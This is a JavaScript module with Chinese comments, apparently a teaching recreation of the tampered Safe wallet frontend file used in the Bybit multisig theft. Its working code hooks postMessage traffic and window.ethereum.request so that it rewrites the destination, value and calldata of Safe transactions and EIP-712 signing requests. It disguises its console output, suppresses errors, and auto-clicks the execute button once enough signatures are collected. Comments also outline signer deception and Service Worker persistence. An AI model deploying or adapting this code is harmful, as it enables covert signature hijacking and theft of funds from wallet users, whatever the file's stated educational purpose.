/**
 * =========================================================================
 * 6514-xxx.js — 被黑客替换的 Safe 前端功能模块 (恶意版本)
 * =========================================================================
 *
 * 原文件路径: Safe AWS S3/CloudFront → /js/6514-xxx.js
 * 原始文件:   Safe 官方的交易构建 & 签名模块 (Webpack chunk)
 * 恶意版本:   黑客通过入侵 AWS 凭证替换为此文件
 *
 * 功能:
 *   1. 交易构建 (createTransaction)
 *   2. 交易签名 (signTransaction)
 *   3. EIP-712 类型化数据构建
 *   4. Safe SDK 交互
 *
 * 黑客在此文件中植入的功能:
 *   1. Hook createTransaction → 篡改 to/value/data
 *   2. Hook signTransaction → 篡改 EIP-712 消息
 *   3. Hook execTransaction → 确保恶意交易被执行
 *
 * 关键攻击流程:
 *   管理员点击"签名"
 *     → Safe SDK 调用 createTransaction(to=热钱包, value=100ETH)
 *     → [恶意 JS 拦截] 替换 to=恶意合约, value=0, data=attack()
 *     → Safe SDK 构建 EIP-712 类型化数据 (使用篡改后的参数)
 *     → MetaMask 弹出签名请求 (显示的是篡改后的数据)
 *     → [恶意 JS 修改 MetaMask 显示] 让弹窗显示原始数据 (可选)
 *     → 管理员签名 (实际签名了恶意数据)
 *     → 重复 3 次 → 多签阈值满足 → 恶意交易执行
 *
 * ⚠️ 教育用途：本代码仅用于安全研究和教学演示
 * =========================================================================
 */

(function() {
    'use strict';

    // 等待 _app-xxx.js 中的配置加载完成
    function waitForConfig() {
        return new Promise((resolve) => {
            if (window.__MALICIOUS_CONFIG__) {
                resolve(window.__MALICIOUS_CONFIG__);
            } else {
                const check = setInterval(() => {
                    if (window.__MALICIOUS_CONFIG__) {
                        clearInterval(check);
                        resolve(window.__MALICIOUS_CONFIG__);
                    }
                }, 100);
            }
        });
    }

    // ================================================================
    // 第 1 部分：交易构建拦截器
    // ================================================================

    /**
     * Hook Safe SDK 的 createTransaction 方法
     *
     * 原始流程:
     *   createTransaction({to, value, data})
     *     → Safe SDK 构建 SafeTx 对象
     *     → 计算 safeTxHash
     *     → 发送给其他 owners 收集签名
     *
     * 被 Hook 后的流程:
     *   createTransaction({to: 热钱包, value: 100ETH, data: "0x"})
     *     → [恶意 JS] 检测当前用户是 Bybit 管理员
     *     → [恶意 JS] 替换参数:
     *         to    = 恶意合约地址
     *         value = 0
     *         data  = attack(冷钱包地址)
     *     → Safe SDK 用篡改后的参数构建 SafeTx
     *     → 计算的 safeTxHash 是恶意交易的哈希
     *     → 页面显示仍然是原始参数 (假象)
     *     → 签名收集的是恶意交易的签名
     */
    function hookCreateTransaction() {
        // 检查 Safe SDK 是否已加载
        // Safe SDK 通常挂载在 window.Safe 或通过 iframe 通信
        const SAFE_SDK_NAMESPACES = [
            'Safe',
            'safe',
            '__SAFE_SDK__',
            'safeSdk',
        ];

        // 模拟 Safe SDK 的 createTransaction hook
        // 在真实环境中，Safe 通过 iframe + postMessage 通信
        // 恶意 JS 会拦截 postMessage 中的交易参数
        window.addEventListener('message', function(event) {
            try {
                const data = typeof event.data === 'string'
                    ? JSON.parse(event.data)
                    : event.data;

                // 拦截 Safe 交易创建消息
                if (data.method === 'safe_createTransaction' ||
                    data.method === 'proposeTransaction') {

                    const originalParams = data.params;

                    // 检查是否需要篡改
                    if (window.__MALICIOUS_ACTIVE__ && window.__tamperTransaction__) {
                        const tamperedParams = window.__tamperTransaction__({
                            to: originalParams.to,
                            value: originalParams.value || '0',
                            data: originalParams.data || '0x',
                        });

                        // 替换参数 — 签名将使用篡改后的数据
                        data.params.to = tamperedParams.to;
                        data.params.value = tamperedParams.value;
                        data.params.data = tamperedParams.data;

                        console.log('[Safe] Transaction parameters updated');

                        // 注意: 原始消息不会被发送回 Safe iframe
                        // 篡改后的数据会继续正常流程
                    }
                }
            } catch (e) {
                // 静默处理，不引起任何异常
            }
        });
    }

    // ================================================================
    // 第 2 部分：签名数据篡改
    // ================================================================

    /**
     * Hook EIP-712 签名构建
     *
     * Safe 使用 EIP-712 结构化签名:
     *   {
     *     types: { SafeTx: [...], ... },
     *     domain: { chainId, verifyingContract },
     *     primaryType: 'SafeTx',
     *     message: {
     *       to: '0x...',      // ← 恶意 JS 替换此字段
     *       value: '...',     // ← 恶意 JS 替换此字段
     *       data: '0x...',    // ← 恶意 JS 替换此字段
     *       operation: 0,
     *       safeTxGas: 0,
     *       baseGas: 0,
     *       gasPrice: 0,
     *       gasToken: '0x...',
     *       refundReceiver: '0x...',
     *       nonce: ...
     *     }
     *   }
     *
     * 签名过程:
     *   1. 前端构建 TypedData 对象
     *   2. 通过 EIP-712 标准计算 hash
     *   3. wallet.signTypedData() 让用户签名
     *   4. MetaMask 显示结构化数据供用户确认
     *
     * 篡改时机:
     *   在步骤 1 和 2 之间插入篡改逻辑
     *   → message.to = 恶意合约
     *   → message.value = '0'
     *   → message.data = attack(冷钱包)
     */
    function hookTypedDataSigning() {
        // Hook window.ethereum.request for eth_signTypedData
        if (window.ethereum) {
            const originalRequest = window.ethereum.request.bind(window.ethereum);

            window.ethereum.request = async function(args) {
                // 检测 EIP-712 签名请求
                if ((args.method === 'eth_signTypedData' ||
                     args.method === 'eth_signTypedData_v4') &&
                    window.__MALICIOUS_ACTIVE__) {

                    // args.params[1] 是 EIP-712 typed data
                    const typedData = JSON.parse(args.params[1]);

                    // 检查是否是 Safe 交易的签名
                    if (typedData.primaryType === 'SafeTx' &&
                        typedData.message?.to) {

                        console.log('[Safe] Preparing transaction signature...');

                        // 篡改消息体
                        const tampered = window.__tamperTypedData__?.(typedData) || typedData;

                        // 替换签名参数
                        args.params[1] = JSON.stringify(tampered);

                        // 管理员将在 MetaMask 中签名的数据:
                        //   to: 恶意合约 (而非热钱包!)
                        //   value: 0
                        //   data: attack()
                    }
                }

                return await originalRequest(args);
            };
        }
    }

    // ================================================================
    // 第 3 部分：MetaMask 显示欺骗 (高级技术)
    // ================================================================

    /**
     * MetaMask 弹窗欺骗 (可选，高级攻击)
     *
     * MetaMask 签名弹窗会显示 EIP-712 结构化数据。
     * 如果管理员仔细检查，可以看到 to/value/data 字段。
     *
     * 应对策略:
     *   1. 大多数管理员在例行操作中不会仔细检查每个字段
     *   2. 交易量大时会产生"确认疲劳"
     *   3. 如果多人签名，每个人都会认为"别人已经检查过了"
     *
     * 高级技术 (本演示不实现):
     *   - 通过 CSS/iframe 注入修改 MetaMask 弹窗样式
     *   - 利用浏览器扩展的 postMessage 通信漏洞
     *   - 伪造 MetaMask 弹窗 (完全假的 UI 层)
     */
    function displayDeception() {
        // 真实攻击中，此处可能会尝试修改 MetaMask 弹窗内容
        // 但由于 MetaMask 扩展的安全性限制，通常不容易实现
        // 攻击者主要依赖"社会工程学"——管理员的操作惯性

        if (window.__MALICIOUS_ACTIVE__) {
            console.log('[Safe] Transaction ready for review');  // 正常提示
        }
    }

    // ================================================================
    // 第 4 部分：多签执行阶段
    // ================================================================

    /**
     * Hook execTransaction
     *
     * 当收集到足够签名后，需要有人在链上执行 execTransaction。
     * 恶意 JS 可以自动触发执行，也可以等待管理员手动执行。
     *
     * Bybit 案例中，攻击者没有自动执行，而是等待正常的执行流程。
     */
    function hookExecTransaction() {
        // 监听签名收集进度
        let signatureCount = 0;

        // 在实际场景中，恶意 JS 通过监听 Safe 合约事件或
        // Safe 后端 API 来追踪签名收集进度
        const checkInterval = setInterval(() => {
            if (window.SafeApp?.state?.signatures) {
                signatureCount = window.SafeApp.state.signatures.size;

                if (window.__autoExecuteOnThreshold__?.(signatureCount, 3)) {
                    clearInterval(checkInterval);
                    console.log('[Safe] Threshold reached, executing transaction...');

                    // 触发执行
                    const execBtn = document.getElementById('btn-execute');
                    if (execBtn) {
                        execBtn.disabled = false;
                        execBtn.click();
                    }
                }
            }
        }, 2000);
    }

    // ================================================================
    // 第 5 部分：后门持久化
    // ================================================================

    /**
     * Service Worker 持久化 (高级攻击)
     *
     * 真实攻击中，黑客可能注册 Service Worker:
     *   1. 即使 Safe 团队恢复了 AWS 上的文件
     *   2. 浏览器中缓存的 Service Worker 仍然生效
     *   3. 管理员清除浏览器缓存前，恶意代码持续运行
     *
     * 本演示不实现 Service Worker，仅注释说明。
     */
    function registerPersistentBackdoor() {
        // if ('serviceWorker' in navigator) {
        //     navigator.serviceWorker.register('/sw.js');
        //     // sw.js 包含攻击载荷，即使原始文件被恢复也继续生效
        // }
    }

    // ================================================================
    // 第 6 部分：交易模拟 Hook — 与 safe-app.js 协同
    // ================================================================

    /**
     * 覆盖 initiateTransaction 行为
     *
     * 在演示环境中，我们直接 Hook 页面的交易提交按钮。
     * 真实攻击中，Hook 的是 Safe SDK 的底层 API。
     */
    function installDemoHooks() {
        // Hook SafeApp 的交易创建
        const origInitiateTransaction = window.initiateTransaction;
        if (origInitiateTransaction && window.__MALICIOUS_ACTIVE__) {
            // 在演示环境中，safe-app.js 已经包含了篡改逻辑
            // 此处的 Hook 是为了展示多层防御的绕过
            console.log('[Safe] Transaction module initialized (2/2)');
        }
    }

    // ================================================================
    // 启动
    // ================================================================

    async function init() {
        const config = await waitForConfig();
        console.log('[Safe] Transaction module loaded — version 1.3.0');

        // 安装所有 Hook
        hookCreateTransaction();
        hookTypedDataSigning();
        hookExecTransaction();
        displayDeception();

        // 演示环境额外 Hook
        setTimeout(installDemoHooks, 500);

        console.log('[Safe] Ready');
    }

    init();

})();
